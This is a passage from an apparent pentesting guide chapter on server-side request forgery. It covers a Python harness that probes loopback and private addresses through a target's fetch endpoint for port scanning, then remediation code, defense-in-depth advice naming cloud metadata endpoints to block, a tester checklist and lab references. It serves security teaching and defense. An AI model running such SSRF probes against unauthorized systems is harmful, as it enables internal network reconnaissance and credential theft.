  -w internal-hosts.txt -mc all -rate 5
```

Custom Python harness for response/timing differences:

```python
import requests, time

def probe(base, target):
    t0 = time.time()
    try:
        r = requests.get(base, params={"url": target}, timeout=10)
        return r.status_code, len(r.content), round(time.time() - t0, 2), r.text[:80]
    except Exception as e:
        return "ERR", 0, round(time.time() - t0, 2), type(e).__name__

for url in ["http://127.0.0.1:80/", "http://127.0.0.1:1/", "http://10.255.255.1:81/"]:
    print(url, probe("https://$TARGET/api/fetch", url))
```

Rate-limit and scope-limit every scan. An SSRF port scan is still a port scan.

---

## 11. Remediation

### 11.1 Root cause

Do not accept arbitrary destinations. If the feature requires fetching a user-supplied URL:

1. **Allowlist destinations** (hostnames or explicit URL prefixes) rather than denylisting bad ones.
2. **Resolve and pin**: resolve the hostname once, validate every returned IP against a policy (no loopback, RFC1918, link-local, multicast, unspecified, IPv6 ULA, metadata ranges), then connect to the validated IP with the original `Host`/SNI. Reject if any resolved address is disallowed.
3. **Disable redirects** or re-validate every hop with the same policy. A redirect is a new destination.
4. **Protocol allowlist**: `https` only for user-supplied URLs; never `file`, `gopher`, `dict`, `ftp`, `ldap`, `jar`, `netdoc`.
5. **No ambient authority**: the fetcher should not carry cookies, `Authorization`, cloud role credentials, or internal mTLS. Use a dedicated egress proxy with its own identity.
6. **Network segmentation**: the fetcher runs in a subnet that cannot reach metadata, control planes, or databases; egress allowlist at the firewall.

### 11.2 Implementation sketch

```python
import ipaddress, socket
from urllib.parse import urlsplit

ALLOWED = {"api.example.com", "cdn.example.com"}

def resolve_checked(host: str, port: int):
    infos = socket.getaddrinfo(host, port, proto=socket.IPPROTO_TCP)
    addrs = []
    for family, _, _, _, sockaddr in infos:
        ip = ipaddress.ip_address(sockaddr[0])
        if (ip.is_private or ip.is_loopback or ip.is_link_local
                or ip.is_multicast or ip.is_reserved or ip.is_unspecified):
            raise ValueError("destination not allowed")
        addrs.append((family, sockaddr))
    if not addrs:
        raise ValueError("no addresses")
    return addrs

def validate(url: str):
    u = urlsplit(url)
    if u.scheme != "https" or u.hostname not in ALLOWED:
        raise ValueError("scheme or host not allowed")
    return u, resolve_checked(u.hostname, u.port or 443)
```

Then connect to the pinned address (custom `HTTPAdapter`/dialer), set `Host` and SNI to the original hostname, disable redirects, cap response size, set short timeouts, and never return raw internal error text.

### 11.3 Defense in depth

- **Cloud**: enforce IMDSv2 (`HttpTokens=required`, low hop limit), least-privilege instance roles, workload identity instead of node roles, metadata egress blocked at the network layer where possible.
- **Kubernetes**: NetworkPolicy denying egress to metadata and control planes; service-account token projection with short TTL and audience binding.
- **WAF/egress proxy**: log and alert on requests to `169.254.169.254`, `metadata.google.internal`, `100.100.100.200`, and RFC1918; block by default.
- **Response handling**: return only the status and a content-type-checked, size-limited body; never reflect raw errors.
- **Libraries**: use SSRF-safe URL fetchers (`safeurl` in Go, custom `requests` adapters, `ssrf-req-filter` in Node) as a second layer, not the only layer.
- **Testing**: unit tests for encoded IPs, redirects, DNS rebinding, and IPv6; integration test with a fake metadata endpoint.

---

## 12. Checklist

- [ ] Mapped every URL-taking feature (fetch, preview, import, webhook, avatar, PDF, screenshot, OIDC)
- [ ] Sent a unique canary to `$COLLAB`; confirmed source IP and User-Agent
- [ ] Ran a negative control (invalid host) to rule out false callbacks
- [ ] Confirmed loopback reach with open/closed port differential
- [ ] Tested `file://`, `gopher://`, `dict://` acceptance
- [ ] Tested redirect following and cross-scheme redirects
- [ ] Tested alternate IP representations and DNS names
- [ ] Tested parser differentials against the exact stack
- [ ] Tested second-order/stored fetch with a delayed callback
- [ ] Checked metadata exposure only to the depth authorized; redacted secrets
- [ ] Enumerated internal services only in the authorized range; rate-limited
- [ ] Escalated only to the approved impact tier; cleaned up test artifacts
- [ ] Captured raw requests, responses, timings, and callback logs
- [ ] Reported root cause (validation layer, redirect handling, network policy) and a concrete fix

---

## 13. Labs and references

- **PortSwigger Web Security Academy** — SSRF labs: basic, blacklist bypass, whitelist bypass, redirect bypass, blind with Collaborator, blind via shellshock, and cloud metadata.
- **OWASP Juice Shop**, **DVWA**, **bWAPP**, **WebGoat** — SSRF and URL-fetch exercises.
- **HackTheBox** web challenges and retired machines; **TryHackMe** SSRF rooms.
- **PayloadsAllTheThings** — SSRF and URL bypass lists.
- **ssrfmap**, **gopherus**, **interactsh**, **Burp Collaborator** documentation.
- Cloud docs: AWS IMDSv2, ECS/EKS credential endpoints, GCP metadata server, Azure Instance Metadata Service, Alibaba and Oracle metadata.
- **OWASP**: SSRF Prevention Cheat Sheet, WSTG-INPV-19, ASVS V12/V14.
- **PortSwigger Research**: "SSRF exploitation" and parser-differential write-ups; "Top 10 web hacking techniques" SSRF entries.
- **Capital One 2019** public incident write-ups (pattern reference, not a payload source).

**Next:** [07 XML External Entity injection](07-xxe.md) · [Chains: SSRF → cloud](../chains/01-ssrf-to-cloud.md) · [Payload card](../payloads/ssrf.md) · [Cloud checklist](../checklists/cloud.md)
